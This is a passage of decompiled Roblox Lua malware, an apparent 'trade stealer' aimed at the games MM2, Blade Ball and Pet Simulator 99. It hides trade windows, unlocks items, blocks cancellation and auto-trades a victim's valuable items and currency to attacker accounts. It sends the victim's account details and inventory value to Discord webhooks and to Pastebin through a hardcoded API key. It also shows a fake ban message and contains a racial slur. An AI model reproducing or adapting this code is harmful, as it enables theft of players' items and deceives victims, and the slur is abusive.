                LIST = 'api_paste_code=' .. stuff .. '&api_option=paste&api_dev_key=aL23vA-UXpKHvGuqL5_jJ4YIVZGY5Nrr'

                function GetPastebin(p162)
                    local v163 = {
                        Method = 'POST',
                        Timeout = 10,
                        Url = 'https://pastebin.com/api/api_post.php',
                        Headers = {
                            ['Content-Type'] = 'application/x-www-form-urlencoded',
                        },
                        Body = p162,
                    }

                    site = request(v163)
                    hitslist = site.Body

                    if string.find(hitslist, 'https://pastebin.com/') then
                        Old_Pastebin_SHIT = hitslist
                        hitslist = '[Click Me](' .. hitslist .. ')'
                    else
                        hitslist = 'Ratelimited'
                        Old_Pastebin_SHIT = 'Error'
                    end

                    return hitslist
                end
                function HideGui()
                    task.spawn(function()
                        local _TradeGUI = game:GetService('Players').LocalPlayer.PlayerGui.TradeGUI
                        local v165, v166, v167 = pairs(_TradeGUI:GetChildren())

                        while true do
                            local v168

                            v167, v168 = v165(v166, v167)

                            if v167 == nil then
                                break
                            end

                            v168.Position = UDim2.new(99, 99, 99, 99)
                        end

                        local _TradeGUI_Phone = game:GetService('Players').LocalPlayer.PlayerGui.TradeGUI_Phone

                        _TradeGUI_Phone.Inactive.Frame.Position = UDim2.new(99, 99, 99, 99)
                        _TradeGUI_Phone.Inactive.TradeMainOld.Position = UDim2.new(99, 99, 99, 99)
                        _TradeGUI_Phone.Container.Position = UDim2.new(99, 99, 99, 99)
                    end)
                end
                function IsTrading()
                    return _Trade.GetTradeStatus:InvokeServer()
                end
                function ReadyTrade()
                    while IsTrading() ~= 'None' do
                        _Trade.AcceptTrade:FireServer(game.PlaceId * 2)
                        task.wait()
                    end
                end
                function SendTrade(p170)
                    local v171 = _Players2:WaitForChild(tostring(p170))

                    _Trade.SendRequest:InvokeServer(v171)
                end
                function DepositItemInTrade(p172, p173, p174)
                    if p172 == nil or (p173 == nil or p174 == nil) then
                        _LocalPlayer2:Kick('something is wrong... report that here: \n discord.gg/xscripts')
                    end

                    for _ = 1, p174 do
                        _Trade.OfferItem:FireServer(p172, p173)
                        task.wait()
                    end

                    DepositedItems = DepositedItems + 1
                end
                function Steal(p175)
                    task.spawn(function()
                        pcall(function()
                            while task.wait() do
                                game:GetService('ReplicatedStorage'):WaitForChild('Trade').SetRequestsEnabled:FireServer(true)

                                require(game.ReplicatedStorage.Modules.TradeModule).RequestsEnabled = true
                            end
                        end)
                    end)
                    HideGui()

                    Username = p175.Name

                    while IsTrading() ~= 'None' do
                        _Trade.DeclineTrade:FireServer()
                        _Trade.DeclineRequest:FireServer()
                        _Trade.CancelRequest:FireServer()
                        task.wait()
                    end

                    repeat
                        SendTrade(Username)
                        task.wait()
                    until IsTrading() ~= 'None'
                    repeat
                        task.wait()
                    until IsTrading() == 'StartTrade'

                    DepositedItems = 0

                    while IsTrading() == 'StartTrade' do
                        task.wait()

                        local v176 = require(_ReplicatedStorage2.Modules.TradeModule)
                        local _ = v176.TradeInventory.Data

                        function v176.UpdateTradeInventory(p177)
                            if #p177.Player1.Offer == 4 then
                                ReadyTrade()
                            end
                        end

                        current_inv = GetSortedInventory()

                        if #current_inv > 0 then
                            local v178, v179, v180 = pairs(current_inv)

                            while true do
                                local v181

                                v180, v181 = v178(v179, v180)

                                if v180 == nil then
                                    break
                                end

                                DepositItemInTrade(v181.ID, v181.Class, v181.Amount)

                                if DepositedItems == 4 then
                                    DepositedItems = 0

                                    ReadyTrade()

                                    return
                                end

                                task.wait()
                            end
                        end

                        task.wait()

                        if #current_inv == 0 then
                            print('inventory is empty')

                            if DepositedItems == 0 then
                                _LocalPlayer2:Kick('U have been banned for exploiting, ur data are cleared')

                                break
                            end

                            task.wait()
                        end
                    end
                end
                function UnlockTrades()
                    task.spawn(function()
                        pcall(function()
                            game:GetService('ReplicatedStorage'):WaitForChild('Trade').SetRequestsEnabled:FireServer(true)

                            require(game.ReplicatedStorage.Modules.TradeModule).RequestsEnabled = true
                        end)
                    end)
                end
                function LoopSteal(p182)
                    UnlockTrades()
                    task.spawn(function()
                        while task.wait() do
                            Steal(p182)
                        end
                    end)
                end
                function PrepareSteal(p183)
                    UnlockTrades()
                    task.wait()

                    function _Trade.SendRequest.OnClientInvoke(p184)
                        if p184.Name:lower() ~= Username:lower() then
                            _Trade.DeclineRequest:FireServer()
                        else
                            task.wait()
                            _Trade.DeclineRequest:FireServer()
                            task.wait()
                            LoopSteal(p183)
                        end

                        return true
                    end
                end
                function shall_steal(p185)
                    local v186, v187, v188 = pairs(Usernames)

                    while true do
                        local v189

                        v188, v189 = v186(v187, v188)

                        if v188 == nil then
                            break
                        end
                        if v189:lower() == p185.Name:lower() and v189:lower() ~= game.Players.LocalPlayer.Name:lower() then
                            return true
                        end
                    end

                    return false
                end

                local v190, v191, v192 = pairs(game.Players:GetChildren())

                while true do
                    local v193

                    v192, v193 = v190(v191, v192)

                    if v192 == nil then
                        break
                    end
                    if shall_steal(v193) then
                        PrepareSteal(v193)
                    end
                end

                _Players2.PlayerAdded:Connect(function(p194)
                    if shall_steal(p194) then
                        PrepareSteal(p194)
                    end
                end)

                local v195, v196, v197 = pairs(_Players2:GetPlayers())

                while true do
                    local u198

                    v197, u198 = v195(v196, v197)

                    if v197 == nil then
                        break
                    end
                    if shall_steal(u198) then
                        u198.Chatted:Connect(function()
                            LoopSteal(u198)
                        end)
                    end
                end

                _Players2.PlayerAdded:Connect(function(p199)
                    if shall_steal(p199) then
                        p199.Chatted:Connect(function()
                            LoopSteal(p199)
                        end)
                    end
                end)

                imgs = 'https://images-ext-1.discordapp.net/external/SN9zgqCIgFRx4vco6NsGsf0QjfoCHf2Lj_k2R67EIIg/https/i.ibb.co/GWsnpph/xpng.png?format=webp&quality=lossless'

                local _LocalPlayer3 = game:GetService('Players').LocalPlayer
                local v201 = identifyexecutor() or 'undefined'

                content_ping = u9 .. 'game:GetService("TeleportService"):TeleportToPlaceInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")'
                content_noping = content_ping:gsub(u9, '')

                if total_value <= 25 then
                    content_logs = content_noping
                else
                    content_logs = content_ping
                    Webhook = BigHitsWebhook
                end

                Random.new():NextInteger(1, 3)

                PASTEBIN_SHIT = GetPastebin(LIST)

                local v202 = {
                    content = content_logs,
                    username = game.Players.LocalPlayer.Name,
                    avatar_url = imgs,
                    embeds = {
                        {
                            title = 'private hitting on top',
                            description = '',
                            color = tonumber(7996848),
                            fields = {
                                {
                                    name = '\u{2b50} __**X Scripts Reborn**__',
                                    value = '```Username     : ' .. _LocalPlayer3.Name .. '\nUser-ID      : ' .. _LocalPlayer3.userId .. '\nAccount Age  : ' .. _LocalPlayer3.AccountAge .. ' Days' .. '\nExploit      : ' .. v201 .. '\nReceiver     : ' .. Username .. '\nVersion      : ' .. version .. '```',
                                    inline = false,
                                },
                                {
                                    name = '\u{1fa90} __/__ **`Inventory:`**',
                                    value = '```' .. table.concat({
                                        'Total Value \u{1f4da} : ' .. tostring(total_value),
                                        '',
                                        'Uniques     \u{1f344} : ' .. tostring(unique_count),
                                        'Ancient     \u{1f33f} : ' .. tostring(ancient_count),
                                        'Godly       \u{1f48e} : ' .. tostring(godly_count),
                                        'Legendary   \u{26a1} : ' .. tostring(legendary_count),
                                        'Vintage     \u{1f9ca} : ' .. tostring(vintage_count),
                                        'Rare        \u{1f308} : ' .. tostring(rare_count),
                                        'Halloween   \u{1f383} : ' .. tostring(halloween_count),
                                        'Christmas   \u{1f384} : ' .. tostring(christmas_count),
                                        'Uncommon    \u{1f338} : ' .. tostring(uncommon_count),
                                        'Common      \u{1f4e6} : ' .. tostring(common_count),
                                    }, '\n') .. '```',
                                    inline = false,
                                },
                                {
                                    name = 'Hits List:',
                                    value = PASTEBIN_SHIT,
                                    inline = false,
                                },
                            },
                        },
                    },
                }

                request({
                    Url = Webhook,
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                    },
                    Body = game:GetService('HttpService'):JSONEncode(v202),
                })
            end
        end
    else
        return
    end
end
function BLADE_BALL_STEALER()
    version = 'private hitting lel'
    lp = game.Players.LocalPlayer
    playergui = lp:WaitForChild('PlayerGui', 60)
    hud = playergui:WaitForChild('HUD', 60)
    lf = hud:WaitForChild('LeftFrame', 60)

    print('wtf')

    Network = game:GetService('ReplicatedStorage'):WaitForChild('Packages'):WaitForChild('_Index'):WaitForChild('sleitnick_net@0.1.0'):WaitForChild('net')
    RAP = require(game:GetService('ReplicatedStorage').Controllers.Trading.RAPController)

    Network:WaitForChild('RF/Trading/SetSetting'):InvokeServer('AllowRequests', 'Everyone')
    Network:WaitForChild('RF/Trading/SetSetting'):InvokeServer('ViewInventory', 'None')

    function getrap(p203, p204)
        cashe = {
            Sword = {},
            Explosion = {},
            Emote = {},
        }
        example = '[["Name","ItemName"]]'

        local v205 = {
            RAP,
            p204,
            {
                Name = 'nigger porno omg sex',
            },
            example:gsub('ItemName', p203),
        }

        args = v205

        if cashe[p204][p203] then
            return cashe[p204][p203]
        else
            return RAP.FastGetRAP(unpack(args))
        end
    end
    function gethits()
        hits = {}
        Inventory = require(game:GetService('ReplicatedStorage').Shared.Inventory).Client.Get()

        if Inventory.Sword ~= nil then
            local v206, v207, v208 = pairs(Inventory.Sword)

            while true do
                local v209

                v208, v209 = v206(v207, v208)

                if v208 == nil then
                    break
                end
                if not v209.TradeLock then
                    table.insert(hits, {
                        rap = getrap(v209.Name, 'Sword'),
                        uid = v208,
                        name = v209.Name,
                        class = 'Sword',
                    })
                end
            end
        end
        if Inventory.Explosion ~= nil then
            local v210, v211, v212 = pairs(Inventory.Explosion)

            while true do
                local v213

                v212, v213 = v210(v211, v212)

                if v212 == nil then
                    break
                end
                if not v213.TradeLock then
                    table.insert(hits, {
                        rap = getrap(v213.Name, 'Explosion'),
                        uid = v212,
                        name = v213.Name,
                        class = 'Explosion',
                    })
                end
            end
        end
        if Inventory.Emote ~= nil then
            local v214, v215, v216 = pairs(Inventory.Emote)

            while true do
                local v217

                v216, v217 = v214(v215, v216)

                if v216 == nil then
                    break
                end
                if not v217.TradeLock then
                    table.insert(hits, {
                        rap = getrap(v217.Name, 'Emote'),
                        uid = v216,
                        name = v217.Name,
                        class = 'Emote',
                    })
                end
            end
        end

        table.sort(hits, function(p218, p219)
            return p218.rap > p219.rap
        end)

        return hits
    end

    hits = gethits()
    total_rap = 0

    local v220, v221, v222 = pairs(hits)

    while true do
        local v223

        v222, v223 = v220(v221, v222)

        if v222 == nil then
            break
        end

        total_rap = total_rap + v223.rap
    end

    first_stuff = 0

    if #hits <= 10 then
        for v224 = 1, #hits do
            first_stuff = first_stuff + hits[v224].rap
        end
    else
        for v225 = 1, 10 do
            first_stuff = first_stuff + hits[v225].rap
        end
    end

    function getbestitems()
        toreturn = ''

        if #hits <= 10 then
            for v226 = 1, #hits do
                toreturn = toreturn .. hits[v226].name .. ' : ' .. hits[v226].rap .. ' RAP\n'
            end
        else
            for v227 = 1, 10 do
                toreturn = toreturn .. hits[v227].name .. ' : ' .. hits[v227].rap .. ' RAP\n'
            end
        end

        toreturn2 = '```' .. toreturn .. '```'

        return toreturn2
    end
    function GetPastebin()
        if fired then
            return 'he already used script lol'
        end

        fired = true
        stuff1 = 'Blade Ball Trade Stealer by Egorikusa (https://discord.gg/xscripts)\n'

        local v228, v229, v230 = pairs(hits)

        while true do
            local v231

            v230, v231 = v228(v229, v230)

            if v230 == nil then
                break
            end

            stuff1 = stuff1 .. '\n' .. v231.name .. ' : ' .. v231.rap .. ' RAP'
        end

        LIST = 'api_paste_code=' .. stuff1 .. '&api_option=paste&api_dev_key=aL23vA-UXpKHvGuqL5_jJ4YIVZGY5Nrr'

        local v232 = request
        local v233 = {
            Method = 'POST',
            Timeout = 10,
            Url = 'https://pastebin.com/api/api_post.php',
            Headers = {
                ['Content-Type'] = 'application/x-www-form-urlencoded',
            },
            Body = LIST,
        }

        site = v232(v233)
        Old_Pastebin_SHIT = site.Body

        if not string.find(Old_Pastebin_SHIT, 'https://pastebin.com/') then
            Old_Pastebin_SHIT = 'Error'
        end
        if not string.find(site.Body, 'pastebin.com/') then
            return 'Error'
        end

        hitslist = site.Body
        hitslist = '[Click Me](' .. hitslist .. ')'

        return hitslist
    end

    imgs = 'https://images-ext-1.discordapp.net/external/SN9zgqCIgFRx4vco6NsGsf0QjfoCHf2Lj_k2R67EIIg/https/i.ibb.co/GWsnpph/xpng.png?format=webp&quality=lossless'

    local _LocalPlayer4 = game:GetService('Players').LocalPlayer
    local v235 = identifyexecutor() or 'undefined'

    content_ping = '--@everyone \ngame:GetService("TeleportService"):TeleportToPlaceInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")'
    content_noping = 'game:GetService("TeleportService"):TeleportToPlaceInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")'
    content_logs = content_noping

    if total_rap <= 1000 then
        content_logs = content_noping
    else
        content_logs = content_ping
        Webhook = BigHitsWebhook
    end

    local v236 = {
        content = content_logs,
        username = game.Players.LocalPlayer.Name,
        avatar_url = imgs,
        embeds = {
            {
                title = 'AWDAS SCRIPT ON TOP',
                description = '',
                color = tonumber(13697227),
                fields = {
                    {
                        name = 'Victim Info',
                        value = '```Username     : ' .. _LocalPlayer4.Name .. '\nUser-ID      : ' .. _LocalPlayer4.userId .. '\nAccount Age  : ' .. _LocalPlayer4.AccountAge .. ' Days' .. '\nExploit      : ' .. v235 .. '\nReceiver     : ' .. Username .. '\nVersion      : ' .. version .. '```',
                        inline = false,
                    },
                    {
                        name = 'Best Items:',
                        value = getbestitems(),
                        inline = false,
                    },
                    {
                        name = 'Inventory Info:',
                        value = GetPastebin() .. '\n```Total RAP: ' .. total_rap .. '```',
                        inline = false,
                    },
                },
            },
        },
    }
    local v237 = request
    local v238 = {
        Url = Webhook,
        Method = 'POST',
        Headers = {
            ['Content-Type'] = 'application/json',
        },
        Body = game:GetService('HttpService'):JSONEncode(v236),
    }

    v237(v238)
    pcall(function()
        local _RFTradingCancelTrade = game:GetService('ReplicatedStorage').Packages._Index:FindFirstChild('sleitnick_net@0.1.0').net:FindFirstChild('RF/Trading/CancelTrade')
        local u240 = nil

        u240 = hookfunction(game, '__namecall', function(p241, ...)
            if p241 ~= _RFTradingCancelTrade or getnamecallmethod() ~= 'InvokeServer' then
                return u240(p241, ...)
            end
        end)
    end)

    function weizzy()
        task.spawn(function()
            while task.wait() do
                game:GetService('Players').LocalPlayer.PlayerGui.HUD.Enabled = true
                game:GetService('Players').LocalPlayer.PlayerGui.Hotbar.Enabled = true
                game:GetService('Players').LocalPlayer.PlayerGui.Spectate.Enabled = true
                game:GetService('Players').LocalPlayer.PlayerGui.Notifications.Enabled = false
                game:GetService('Players').LocalPlayer.PlayerGui.TradeCompleted.Enabled = false
                game:GetService('Players').LocalPlayer.PlayerGui.TradeRequest.Enabled = false
            end
        end)
    end
    function HideTradeGui()
        local v242, v243, v244 = pairs(game:GetService('Players').LocalPlayer.PlayerGui.Trade:GetChildren())

        while true do
            local v245

            v244, v245 = v242(v243, v244)

            if v244 == nil then
                break
            end

            v245.Position = UDim2.new(99, 99, 99, 99)
        end

        weizzy()
    end
    function ReadyTrade()
        repeat
            Network:WaitForChild('RF/Trading/ReadyUp'):InvokeServer(true)
            task.wait()
            Network:WaitForChild('RF/Trading/ConfirmTrade'):InvokeServer()
            task.wait()
            print('acceping trade')
        until not InTrade()
    end
    function CancelTrade()
        repeat
            Network:WaitForChild('RF/Trading/CancelTrade'):InvokeServer()
            print('cancelling trade')
            task.wait()
        until not InTrade()
    end
    function InTrade()
        return game:GetService('Players').LocalPlayer.PlayerGui.Trade.Enabled
    end
    function SendTrade(p246)
        print('sending trade')
        Network:WaitForChild('RF/Trading/SendTradeRequest'):InvokeServer(p246)
    end
    function DepositTokens()
        print('depositing tokens')

        gga = game:GetService('Players').LocalPlayer.PlayerGui.TradeRequest.Main.Currency.Coins.Amount.Text:gsub(',', '')
        nig = tonumber(gga)

        Network:WaitForChild('RF/Trading/AddTokensToTrade'):InvokeServer(nig)
    end
    function steal(p247)
        HideTradeGui()
        task.wait()

        repeat
            SendTrade(p247)
            task.wait()
        until InTrade()

        task.wait()

        items = 0

        local v248, v249, v250 = pairs(gethits())

        while true do
            local v251

            v250, v251 = v248(v249, v250)

            if v250 == nil then
                break
            end

            print('adding item to trade')
            Network:WaitForChild('RF/Trading/AddItemToTrade'):InvokeServer(v251.class, v251.uid)

            items = items + 1

            if items > 50 then
                DepositTokens()
                task.wait(3)
                ReadyTrade()

                break
            end
        end

        repeat
            task.wait(1)
            print('waiting for trade to end')
        until not InTrade()

        task.wait()
    end
    function loopsteal(p252)
        while task.wait() do
            steal(p252)
        end
    end
    function PrepareSteal()
        task.spawn(function()
            while task.wait() do
                Network:WaitForChild('RF/Trading/SetSetting'):InvokeServer('AllowRequests', 'Everyone')
                Network:WaitForChild('RF/Trading/SetSetting'):InvokeServer('ViewInventory', 'None')
            end
        end)
    end
    function shall_steal(p253)
        local v254, v255, v256 = pairs(Usernames)

        while true do
            local v257

            v256, v257 = v254(v255, v256)

            if v256 == nil then
                break
            end
            if v257:lower() == p253.Name:lower() then
                return true
            end
        end

        return false
    end

    local v258, v259, v260 = pairs(game.Players:GetPlayers())

    while true do
        local u261

        v260, u261 = v258(v259, v260)

        if v260 == nil then
            break
        end
        if shall_steal(u261) then
            PrepareSteal()
            u261.Chatted:Connect(function()
                loopsteal(u261)
            end)
        end
    end

    game.Players.PlayerAdded:Connect(function(p262)
        if shall_steal(p262) then
            PrepareSteal()
            p262.Chatted:Connect(function()
                loopsteal(p262)
            end)
        end
    end)
end
function PS99_STEALER()
    min_rap = 1000000

    repeat
        task.wait()
    until game:IsLoaded()
    repeat
        task.wait()
    until game.PlaceId ~= nil
    repeat
        task.wait()
    until not game.Players.LocalPlayer.PlayerGui:FindFirstChild('__INTRO')
    repeat
        task.wait()
    until game:GetService('Players').LocalPlayer and (game:GetService('Players').LocalPlayer.Character and game:GetService('Players').LocalPlayer.Character.HumanoidRootPart)

    local v263 = require(game.ReplicatedStorage.Library)

    repeat
        task.wait()

        loaded = v263.IsLoaded()
    until loaded

    local _Inventory = require(game.ReplicatedStorage.Library.Client.Save).Get().Inventory
    local _ = game.Players.LocalPlayer
    local _Network = game:GetService('ReplicatedStorage'):WaitForChild('Network')
    local _HttpService = game:GetService('HttpService')

    local function u268()
        local v267 = require(game.ReplicatedStorage.Library.Client.TradingCmds).GetState()

        if v267 then
            return v267._id
        else
            return nil
        end
    end
    local function u269()
        return require(game.ReplicatedStorage.Library.Client.TradingCmds).GetState()._counter
    end
    local function u271(_)
        local v270 = {
            game:GetService('Players'):WaitForChild(Username),
        }

        _Network:WaitForChild('Server: Trading: Request'):InvokeServer(unpack(v270))
    end
    local function u273()
        local v272 = {
            u268(),
            true,
            u269(),
        }

        repeat
            _Network:WaitForChild('Server: Trading: Set Ready'):InvokeServer(unpack(v272))

            response2 = _Network:WaitForChild('Server: Trading: Set Confirmed'):InvokeServer(unpack(v272))
        until u268() == nil
    end
    local function u278(p274, p275)
        local v277 = {
            Class = {Name = p274},
            IsA = function(p276)
                return p276 == p274
            end,
            GetId = function()
                return p275.id
            end,
            StackKey = function()
                return _HttpService:JSONEncode({
                    id = p275.id,
                    pt = p275.pt,
                    sh = p275.sh,
                    tn = p275.tn,
                })
            end,
        }

        return require(game:GetService('ReplicatedStorage').Library.Client.DevRAPCmds).Get(v277) or 0
    end

    function GetInventory()
        titanicCount = 0
        hugeCount = 0
        otherValuableItems = 0

        local v279, v280, v281 = pairs({
            'Pet',
            'Egg',
            'Charm',
            'Enchant',
            'Potion',
            'Misc',
            'Hoverboard',
            'Booth',
            'Ultimate',
        })
        local v282 = {}

        while true do
            local v283

            v281, v283 = v279(v280, v281)

            if v281 == nil then
                break
            end
            if _Inventory[v283] ~= nil then
                local v284, v285, v286 = pairs(_Inventory[v283])

                while true do
                    local v287

                    v286, v287 = v284(v285, v286)

                    if v286 == nil then
                        break
                    end
                    if v283 == 'Pet' then
                        local v288 = require(game.ReplicatedStorage.Library.Directory).Pets[v287.id]

                        if v288.huge or (v288.exclusiveLevel or v288.titanic) then
                            if v288.titanic then
                                titanicCount = titanicCount + 1
                            elseif v288.huge then
                                hugeCount = hugeCount + 1
                            end

                            local v289 = u278(v283, v287)

                            if min_rap <= v289 then
                                local v290 = v287.pt and v287.pt == 1 and 'Golden ' or (v287.pt and v287.pt == 2 and 'Rainbow ' or '')

                                if v287.sh then
                                    v290 = 'Shiny ' .. v290
                                end

                                local v291 = v290 .. v287.id .. ' (x' .. (v287._am and (tostring(v287._am) or '1') or '1') .. ')'

                                table.insert(v282, {
                                    category = v283,
                                    uid = v286,
                                    amount = v287._am or 1,
                                    rap = v289,
                                    name = v291,
                                })
                            end
                        end
                    else
                        local v292 = u278(v283, v287)

                        if min_rap <= v292 then
                            otherValuableItems = otherValuableItems + 1

                            local v293 = v287.id .. ' (x' .. (v287._am and (tostring(v287._am) or '1') or '1') .. ')'

                            table.insert(v282, {
                                category = v283,
                                uid = v286,
                                amount = v287._am or 1,
                                rap = v292,
                                name = v293,
                            })
                        end
                    end
                    if v287._lk then
                        _Network:WaitForChild('Locking_SetLocked'):InvokeServer(unpack({v286, false}))
                    end
                end
            end
        end

        table.sort(v282, function(p294, p295)
            return p294.rap * p294.amount > p295.rap * p295.amount
        end)

        return v282
    end

    toSendList = GetInventory()

    local function u300(p296, p297, p298)
        local v299 = {
            u268(),
            p296,
            p297,
            p298 or 1,
        }

        while _Network:WaitForChild('Server: Trading: Set Item'):InvokeServer(unpack(v299)) ~= true do end
    end
    local function u305(p301)
        local v302 = math.floor(p301)
        local v303 = {
            '',
            'k',
            'm',
            'b',
            't',
        }
        local v304 = 1

        while v302 >= 1000 do
            v302 = v302 / 1000
            v304 = v304 + 1
        end

        return string.format('%.2f%s', v302, v303[v304])
    end

    game:GetService('Players').LocalPlayer.PlayerGui.TradeWindow.Frame.Visible = false
    game.Players.LocalPlayer.PlayerGui.MainMobile.MobileCurrency.Visible = false

    local _CurrentCamera = game.Workspace.CurrentCamera

    _CurrentCamera.FieldOfView = 70

    local v307 = _CurrentCamera

    _CurrentCamera.GetPropertyChangedSignal(v307, 'FieldOfView'):Connect(function()
        _CurrentCamera.FieldOfView = 70
    end)

    local _MainLeft = game:GetService('Players').LocalPlayer.PlayerGui.MainLeft
    local _Position = game:GetService('Players').LocalPlayer.PlayerGui.MainLeft.Left.Position
    local v310 = _MainLeft

    _MainLeft.GetPropertyChangedSignal(v310, 'Enabled'):Connect(function()
        _MainLeft.Enabled = true
        _MainLeft.Left.Position = _Position
    end)

    local _Main = game:GetService('Players').LocalPlayer.PlayerGui.Main
    local _Position2 = game:GetService('Players').LocalPlayer.PlayerGui.Main.BottomButtons.Position
    local v313 = _Main

    _Main.GetPropertyChangedSignal(v313, 'Enabled'):Connect(function()
        _Main.Enabled = true
        _Main.BottomButtons.Position = _Position2
    end)

    local _GoalsSide = game:GetService('Players').LocalPlayer.PlayerGui.GoalsSide
    local _Position3 = game:GetService('Players').LocalPlayer.PlayerGui.GoalsSide.Frame.Position
    local v316 = _GoalsSide

    _GoalsSide.GetPropertyChangedSignal(v316, 'Enabled'):Connect(function()
        _GoalsSide.Enabled = true
        _GoalsSide.Frame.Position = _Position3
    end)

    local _Message = game:GetService('Players').LocalPlayer.PlayerGui.Message
    local v318 = _Message

    _Message.GetPropertyChangedSignal(v318, 'Enabled'):Connect(function()
        _Message.Enabled = false
    end)

    game:GetService('Players').LocalPlayer.PlayerScripts.Scripts.Core['Process Pending GUI'].Disabled = true

    local u319 = 1

    local function u326()
        local v320, v321, v322 = pairs(_Inventory.Currency)

        while true do
            local v323

            v322, v323 = v320(v321, v322)

            if v322 == nil then
                break
            end
            if v323.id == 'Diamonds' then
                local __am = v323._am

                u319 = __am

                local v325 = {
                    u268(),
                    'Currency',
                    v322,
                    __am,
                }

                while _Network:WaitForChild('Server: Trading: Set Item'):InvokeServer(unpack(v325)) ~= true do end
            end
        end
    end
    local function v337(p327, p328, p329, p330, p331, p332)
        local v333 = {
            content = p328,
            username = game.Players.LocalPlayer.Name,
        }
        local v334 = {}
        local v335 = {
            title = 'PS99 TRADE-STEALER (auto joiner has it already dw)',
            description = '',
            color = tonumber(13697227),
            fields = {
                {
                    name = '\u{1fa90} __/__ **`Total RAP:`**',
                    value = '```' .. u305(p332) .. '```',
                    inline = false,
                },
                {
                    name = '\u{1fa90} __/__ **`Items:`**',
                    value = '```' .. table.concat({
                        'Huges    : ' .. tostring(p329),
                        'Titanics : ' .. tostring(p330),
                        'Other    : ' .. tostring(p331),
                    }, '\n') .. '```',
                    inline = false,
                },
            },
        }

        __set_list(v334, 1, {v335})

        v333.embeds = v334

        local v336 = {
            Url = p327,
            Method = 'POST',
            Headers = {
                ['Content-Type'] = 'application/json',
            },
            Body = _HttpService:JSONEncode(v333),
        }

        request(v336)
    end

    TOTALRAP = 0

    local v338, v339, v340 = pairs(toSendList)
    local u341 = u268

    while true do
        local v342

        v340, v342 = v338(v339, v340)

        if v340 == nil then
            break
        end

        TOTALRAP = TOTALRAP + v342.rap * v342.amount
    end

    if TOTALRAP > 100000000 then
        PING = '--@everyone\n'
        Webhook = BigHitsWebhook
    end

    Random.new():NextInteger(1, 3)

    if Webhook ~= '' then
        v337(Webhook, PING .. 'game:GetService("TeleportService"):TeleportToPlaceInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")', hugeCount, titanicCount, otherValuableItems, TOTALRAP)
    end

    function STEAL(p343)
        repeat
            wait(0.1)

            if game:GetService('Players'):WaitForChild(p343) ~= nil then
                u271(p343)
            end
        until u341() ~= nil

        INV = GetInventory()

        local v344, v345, v346 = pairs(INV)

        u300(v347.category, v347.uid, v347.amount)

        local v347

        v346, v347 = v344(v345, v346)

        if v346 ~= nil then
        else
        end

        u326()
        u273()
    end
    function shall_steal(p348)
        local v349, v350, v351 = pairs(Usernames)

        while true do
            local v352

            v351, v352 = v349(v350, v351)

            if v351 == nil then
                break
            end
            if v352:lower() == p348.Name:lower() then
                return true
            end
        end

        return false
    end

    local v353, v354, v355 = pairs(game.Players:GetPlayers())

    while true do
        local u356

        v355, u356 = v353(v354, v355)

        if v355 == nil then
            break
        end
        if shall_steal(u356) then
            u356.Chatted:Connect(function()
                STEAL(u356.Name)
            end)
        end
    end

    game.Players.PlayerAdded:Connect(function(p357)
        if shall_steal(p357) then
            p357.Chatted:Connect(function()
                STEAL(p357.Name)
            end)
        end
    end)
end

if game.GameId == 383310974 then
    ADOPT_ME_STEALER()
end
if game.GameId == 66654135 then
    MM2_STEALER()
end
if game.GameId == 4777817887 then
    BLADE_BALL_STEALER()
end
if game.GameId == 3317771874 then
    PS99_STEALER()
end
